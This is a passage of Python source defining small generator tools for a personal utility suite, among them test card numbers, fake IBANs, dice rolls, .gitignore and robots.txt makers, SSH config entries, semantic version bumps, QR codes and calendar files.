def color_gradient(a, b, steps):
    def hexrgb(x):
        x = required(x, "colour").lstrip("#")
        if len(x) == 3:
            x = "".join(c * 2 for c in x)
        if len(x) != 6 or any(c not in "0123456789abcdefABCDEF" for c in x):
            raise ToolError(f"Not a hex colour: #{x}")
        return tuple(int(x[i:i + 2], 16) for i in (0, 2, 4))
    ca, cb = hexrgb(a), hexrgb(b)
    n = number(steps, "steps", 2, 256)
    out = []
    for i in range(n):
        t = i / (n - 1)
        mix = tuple(round(ca[j] * (1 - t) + cb[j] * t) for j in range(3))
        out.append(f"#{mix[0]:02x}{mix[1]:02x}{mix[2]:02x}")
    return "\n".join(out)


_LICENSES = {
    "MIT": "SPDX-License-Identifier: MIT",
    "Apache-2.0": "SPDX-License-Identifier: Apache-2.0",
    "GPL-3.0-or-later": "SPDX-License-Identifier: GPL-3.0-or-later",
    "BSD-3-Clause": "SPDX-License-Identifier: BSD-3-Clause",
    "MPL-2.0": "SPDX-License-Identifier: MPL-2.0",
}


@tool("license-header", "notice", "License header", "generate",
      "Generate an SPDX copyright header in the comment style of your language",
      line("holder", "Copyright holder", "Your Name"), line("year", "Year", "2026"),
      choice("license", "License", *_LICENSES.keys()),
      choice("comment", "Comment style", "hash (#)", "slashes (//)", "block (/* */)"))
def license_header(holder, year, license, comment):
    h = required(holder, "holder")
    y = required(year, "year")
    lines = [f"Copyright (c) {y} {h}", _LICENSES[license]]
    if comment.startswith("hash"):
        return "\n".join(f"# {ln}" for ln in lines)
    if comment.startswith("slashes"):
        return "\n".join(f"// {ln}" for ln in lines)
    return "/*\n" + "\n".join(f" * {ln}" for ln in lines) + "\n */"


def _luhn_complete(digits: str) -> str:
    total = 0
    for i, ch in enumerate(reversed(digits)):
        d = int(ch)
        if i % 2 == 0:
            d *= 2
            if d > 9:
                d -= 9
        total += d
    return str((10 - total % 10) % 10)


@tool("test-card", "plastic", "Test card numbers", "generate",
      "Generate fake but Luhn-valid card numbers for testing checkout forms (never real accounts)",
      choice("brand", "Brand", "Visa (4)", "Mastercard (5)", "Amex (3)"), line("count", "Count", "3"))
def test_card(brand, count):
    import secrets
    prefix = {"Visa (4)": "4", "Mastercard (5)": "5", "Amex (3)": "34"}[brand]
    length = 15 if brand.startswith("Amex") else 16
    n = number(count, "count", 1, 50)
    out = []
    for _ in range(n):
        body = prefix + "".join(str(secrets.randbelow(10)) for _ in range(length - 1 - len(prefix)))
        out.append(body + _luhn_complete(body))
    return "\n".join(out) + "\n\nFake numbers for testing only — not real accounts."


@tool("test-iban", "teller", "Test IBAN", "generate",
      "Generate a structurally valid (but fake) IBAN for a country code, for testing forms",
      line("country", "Country code", "DE"), line("length", "BBAN length", "18"))
def test_iban(country, length):
    import secrets
    cc = required(country, "country").strip().upper()
    if len(cc) != 2 or not cc.isalpha():
        raise ToolError("Country code is two letters, e.g. DE, HU, GB")
    n = number(length, "length", 10, 30)
    bban = "".join(str(secrets.randbelow(10)) for _ in range(n))
    rearranged = bban + cc + "00"
    numeric = "".join(str(ord(c) - 55) if c.isalpha() else c for c in rearranged)
    check = 98 - int(numeric) % 97
    return f"{cc}{check:02d}{bban}\n\nFake IBAN for testing only."


@tool("dice-roll", "d20", "Roll dice", "generate",
      "Roll dice in NdM notation (e.g. 3d6, 1d20) and show the total",
      line("notation", "Dice", "3d6"))
def dice_roll(notation):
    import secrets
    m = re.fullmatch(r"(\d+)d(\d+)", required(notation, "dice").strip().lower())
    if not m:
        raise ToolError("Use NdM, e.g. 3d6 or 1d20")
    n, sides = int(m.group(1)), int(m.group(2))
    if not 1 <= n <= 100 or not 2 <= sides <= 1000:
        raise ToolError("1-100 dice, each with 2-1000 sides")
    rolls = [secrets.randbelow(sides) + 1 for _ in range(n)]
    return f"rolls: {', '.join(map(str, rolls))}\ntotal: {sum(rolls)}"


@tool("coin-flip", "tossup", "Flip coins", "generate",
      "Flip a number of fair coins and count heads and tails",
      line("count", "Coins", "10"))
def coin_flip(count):
    import secrets
    n = number(count, "count", 1, 10000)
    flips = ["H" if secrets.randbelow(2) else "T" for _ in range(n)]
    heads = flips.count("H")
    return f"{''.join(flips)}\n\nheads {heads}, tails {n - heads}"


@tool("random-colors", "swatch", "Random colours", "generate",
      "Generate a number of random hex colours",
      line("count", "Count", "5"))
def random_colors(count):
    import secrets
    n = number(count, "count", 1, 500)
    return "\n".join(f"#{secrets.randbelow(16**6):06x}" for _ in range(n))


@tool("sample-emails", "decoy", "Sample email addresses", "generate",
      "Generate fake example.com email addresses for test fixtures",
      line("count", "Count", "5"))
def sample_emails(count):
    import secrets
    n = number(count, "count", 1, 500)
    first = ["alex", "sam", "jordan", "casey", "riley", "morgan", "taylor", "jamie", "drew", "quinn"]
    return "\n".join(
        f"{secrets.choice(first)}.{secrets.randbelow(1000):03d}@example.com" for _ in range(n))


@tool("random-pick", "lots", "Pick at random", "generate",
      "Pick a number of items at random from a list you provide (one per line)",
      text("data", "Items (one per line)"), line("count", "How many", "1"))
def random_pick(data, count):
    import secrets
    items = [ln.strip() for ln in required(data, "items").splitlines() if ln.strip()]
    if not items:
        raise ToolError("No items to pick from")
    n = number(count, "count", 1, len(items))
    pool = items[:]
    out = []
    for _ in range(n):
        out.append(pool.pop(secrets.randbelow(len(pool))))
    return "\n".join(out)


GITIGNORE = {
    "python": "__pycache__/\n*.py[cod]\n*.egg-info/\n.venv/\nvenv/\nbuild/\ndist/\n.pytest_cache/\n.mypy_cache/\n.ruff_cache/\n.coverage\nhtmlcov/",
    "node": "node_modules/\ndist/\nbuild/\n.next/\n.nuxt/\ncoverage/\nnpm-debug.log*\nyarn-error.log*\n.pnpm-store/",
    "rust": "target/\n**/*.rs.bk",
    "go": "/bin/\n*.exe\n*.test\n*.out\nvendor/",
    "c/c++": "build/\ncmake-build-*/\n*.o\n*.obj\n*.a\n*.so\n*.dll\n*.exe\ncompile_commands.json",
    "java": "target/\nbuild/\n.gradle/\n*.class\n*.jar\nout/",
    "godot": ".godot/\n.import/\nexport.cfg\nexport_presets.cfg\n*.translation",
    "arduino/esp": ".pio/\nbuild/\n*.bin\n*.elf\n*.map\nsdkconfig.old",
}
GITIGNORE_COMMON = ".env\n.env.*\n!.env.example\n*.log\n.DS_Store\nThumbs.db\n.idea/\n.vscode/\n*.swp\n*~"


@tool("gitignore", "screen", ".gitignore maker", "generate",
      "A sensible .gitignore for a language, with secrets (.env), logs, OS and editor junk always excluded",
      choice("lang", "Language", *GITIGNORE))
def gitignore(lang):
    return f"# {lang}\n{GITIGNORE[lang]}\n\n# secrets, logs, OS and editors\n{GITIGNORE_COMMON}"


AI_CRAWLERS = ("GPTBot", "ChatGPT-User", "OAI-SearchBot", "ClaudeBot", "anthropic-ai", "Google-Extended", "CCBot",
               "PerplexityBot", "Bytespider", "Applebot-Extended", "meta-externalagent", "Amazonbot")


@tool("robots-make", "turnkey", "robots.txt maker", "generate",
      "Write a robots.txt — allow all, block all or block AI crawlers, with private paths and a sitemap",
      choice("policy", "Policy", "allow all", "block AI crawlers", "block all"),
      line("disallow", "Private paths (comma-separated)", "/admin/, /api/"), line("sitemap", "Sitemap URL (optional)"))
def robots_make(policy, disallow, sitemap):
    paths = [p.strip() for p in disallow.split(",") if p.strip()]
    for p in paths:
        if not p.startswith("/") or any(c.isspace() for c in p):
            raise ToolError(f"Path must start with / and have no spaces: {p}")
    out = []
    if policy == "block AI crawlers":
        out += [f"User-agent: {b}" for b in AI_CRAWLERS] + ["Disallow: /", ""]
    out.append("User-agent: *")
    out += ["Disallow: /"] if policy == "block all" else [f"Disallow: {p}" for p in paths] or ["Disallow:"]
    if sitemap.strip():
        if not re.match(r"https?://\S+$", sitemap.strip()):
            raise ToolError("Sitemap must be a full http(s) URL")
        out += ["", f"Sitemap: {sitemap.strip()}"]
    return "\n".join(out) + "\n\n# robots.txt is a request, not access control: protect private paths with auth."


@tool("ssh-host-entry", "waypoint", "SSH config entry", "generate",
      "A ready ~/.ssh/config Host block with user, port, key and jump host",
      line("alias", "Alias", "myserver"), line("hostname", "Host name or IP"), line("user", "User"),
      line("port", "Port", "22"), line("identity", "Key file (optional)", "~/.ssh/id_ed25519"), line("jump", "Jump host (optional)"))
def ssh_host_entry(alias, hostname, user, port, identity, jump):
    vals = {"alias": alias, "hostname": hostname, "user": user, "identity": identity, "jump": jump}
    for k, v in vals.items():
        if any(c.isspace() for c in v.strip()) or "#" in v:
            raise ToolError(f"{k}: no spaces or # allowed")
    out = [f"Host {required(alias, 'alias')}", f"    HostName {required(hostname, 'host name')}"]
    if user.strip():
        out.append(f"    User {user.strip()}")
    p = number(port, "port", 1, 65535)
    if p != 22:
        out.append(f"    Port {p}")
    if identity.strip():
        out += [f"    IdentityFile {identity.strip()}", "    IdentitiesOnly yes"]
    if jump.strip():
        out.append(f"    ProxyJump {jump.strip()}")
    out += ["    ServerAliveInterval 30", "    ForwardAgent no"]
    return "\n".join(out) + f"\n\nthen: ssh {alias.strip()}"


@tool("semver-bump", "promotion", "Next version", "generate",
      "Every next semantic version from the current one — major, minor, patch and pre-releases",
      line("version", "Current version", "1.4.2"), line("preid", "Pre-release label", "rc"))
def semver_bump(version, preid):
    m = re.fullmatch(r"v?(\d+)\.(\d+)\.(\d+)(?:-([0-9A-Za-z.-]+))?(?:\+[0-9A-Za-z.-]+)?", required(version, "version"))
    if not m:
        raise ToolError("Not a semantic version (MAJOR.MINOR.PATCH)")
    if not re.fullmatch(r"[0-9A-Za-z-]+", required(preid, "label")):
        raise ToolError("Label: letters, digits and - only")
    ma, mi, pa = map(int, m.group(1, 2, 3))
    pre = m.group(4)
    if pre:
        parts = pre.split(".")
        nxt_pre = f"{ma}.{mi}.{pa}-" + (".".join(parts[:-1] + [str(int(parts[-1]) + 1)]) if parts[-1].isdigit() else f"{pre}.0")
        release = f"{ma}.{mi}.{pa}"
    else:
        nxt_pre = f"{ma}.{mi}.{pa + 1}-{preid}.0"
        release = None
    major = f"{ma}.0.0" if pre and mi == pa == 0 else f"{ma + 1}.0.0"
    minor = f"{ma}.{mi}.0" if pre and pa == 0 else f"{ma}.{mi + 1}.0"
    rows = [("major", major), ("minor", minor), ("patch", f"{ma}.{mi}.{pa + 1}" if not pre else release),
            ("premajor", f"{ma + 1}.0.0-{preid}.0"), ("preminor", f"{ma}.{mi + 1}.0-{preid}.0"),
            ("prepatch", f"{ma}.{mi}.{pa + 1}-{preid}.0"), ("prerelease", nxt_pre)]
    if release:
        rows.append(("release", release))
    return table(rows, ("bump", "version"))


@tool("qr-make", "inkblot", "QR code", "generate",
      "Any text or link as a QR code in the terminal, also saved as a PNG under ~/ego/output/qr",
      text("data", "Text or URL"), choice("save", "Save PNG", "yes", "no"))
def qr_make(data, save):
    payload = required(data, "text")
    if len(payload.encode()) > 2900:
        raise ToolError("Too long for a QR code (max about 2900 bytes)")
    q, art = qr_matrix(payload)
    out = art + f"\n\n{len(payload.encode())} bytes · version {q.version}"
    if save == "yes":
        folder = OUTPUT / "qr"
        folder.mkdir(parents=True, exist_ok=True)
        target = folder / f"qr-{time.strftime('%Y%m%d-%H%M%S')}.png"
        q.make_image().save(target)
        out += f"\nsaved: {target}"
    return out


def _ics_text(v: str) -> str:
    return re.sub(r"([\;,])", r"\\\1", v).replace("\n", "\\n")


@tool("ics-make", "rendezvous", "Calendar event", "generate",
      "An .ics event file any calendar app imports, saved under ~/ego/output/ics",
      line("title", "Title"), line("start", "Start (YYYY-MM-DD HH:MM, or YYYY-MM-DD for all day)"),
      line("duration", "Duration in minutes (ignored for all day)", "60"), line("location", "Location"),
      text("description", "Description"), choice("reminder", "Reminder", "none", "15 min", "1 hour", "1 day"))
def ics_make(title, start, duration, location, description, reminder):
    from datetime import timedelta

    name = required(title, "title")
    s = required(start, "start")
    stamp = datetime.now(UTC).strftime("%Y%m%dT%H%M%SZ")
    try:
        if re.fullmatch(r"\d{4}-\d{2}-\d{2}", s):
            d = datetime.strptime(s, "%Y-%m-%d")
            when = [f"DTSTART;VALUE=DATE:{d:%Y%m%d}", f"DTEND;VALUE=DATE:{d + timedelta(days=1):%Y%m%d}"]
            shown = f"{d:%Y-%m-%d}, all day"
        else:
            d = datetime.strptime(s, "%Y-%m-%d %H:%M")
            e = d + timedelta(minutes=number(duration, "Duration", 1, 10080))
            when = [f"DTSTART:{d:%Y%m%dT%H%M%S}", f"DTEND:{e:%Y%m%dT%H%M%S}"]
            shown = f"{d:%Y-%m-%d %H:%M} – {e:%Y-%m-%d %H:%M} (local time)"
    except ValueError:
        raise ToolError("Start must look like 2026-12-24 18:00 or 2026-12-24") from None
    lines = ["BEGIN:VCALENDAR", "VERSION:2.0", "PRODID:-//ego//ics-make//EN", "BEGIN:VEVENT",
             f"UID:{uuid_lib.uuid4()}@ego", f"DTSTAMP:{stamp}", *when, f"SUMMARY:{_ics_text(name)}"]
    if location.strip():
        lines.append(f"LOCATION:{_ics_text(location.strip())}")
    if description.strip():
        lines.append(f"DESCRIPTION:{_ics_text(description.strip())}")
    if reminder != "none":
        trig = {"15 min": "-PT15M", "1 hour": "-PT1H", "1 day": "-P1D"}[reminder]
        lines += ["BEGIN:VALARM", "ACTION:DISPLAY", f"DESCRIPTION:{_ics_text(name)}", f"TRIGGER:{trig}", "END:VALARM"]
    lines += ["END:VEVENT", "END:VCALENDAR"]
    body = "\r\n".join(lines) + "\r\n"
    folder = OUTPUT / "ics"
    folder.mkdir(parents=True, exist_ok=True)
    slug = re.sub(r"[^\w-]+", "-", name).strip("-")[:40] or "event"
    target = folder / f"{slug}-{time.strftime('%Y%m%d-%H%M%S')}.ics"
    target.write_bytes(body.encode())
    return f"{name}\n{shown}\nsaved: {target}\n\n" + body.replace("\r\n", "\n")
